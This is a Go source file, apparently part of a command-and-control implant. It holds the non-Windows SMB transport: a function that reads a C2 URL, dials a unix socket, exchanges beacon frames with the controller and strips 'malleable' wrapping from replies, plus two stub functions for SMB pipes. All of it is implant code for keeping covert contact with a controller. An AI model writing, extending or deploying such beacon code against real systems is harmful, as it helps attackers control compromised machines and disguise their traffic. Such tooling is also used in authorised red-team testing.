//go:build !windows
// +build !windows

package main

import (
	"fmt"
	"net"
	"strings"
	"time"
)

func sendSMBBeacon(body []byte) []byte {
	socketPath := strings.TrimPrefix(C2URL, "smb://")
	conn, err := net.Dial("unix", socketPath)
	if err != nil {
		if Debug {
			fmt.Printf("[!] SMB unix socket dial to %s failed: %v\n", socketPath, err)
		}
		return nil
	}
	defer conn.Close()

	conn.SetDeadline(time.Now().Add(30 * time.Second))
	if err := writeBeaconFrame(conn, body); err != nil {
		return nil
	}
	resp, err := readBeaconFrame(conn)
	if err != nil {
		return nil
	}
	return stripMalleableWrapping(resp)
}

// ConnectSMBChildPipe is a no-op on non-Windows platforms.
func ConnectSMBChildPipe(pipeName string) (net.Conn, error) {
	return nil, fmt.Errorf("SMB pipes not supported on this platform")
}

// StartSMBParentPipe is a no-op on non-Windows platforms.
func StartSMBParentPipe(pipeName string) error {
	return fmt.Errorf("SMB parent pipe not supported on this platform")
}
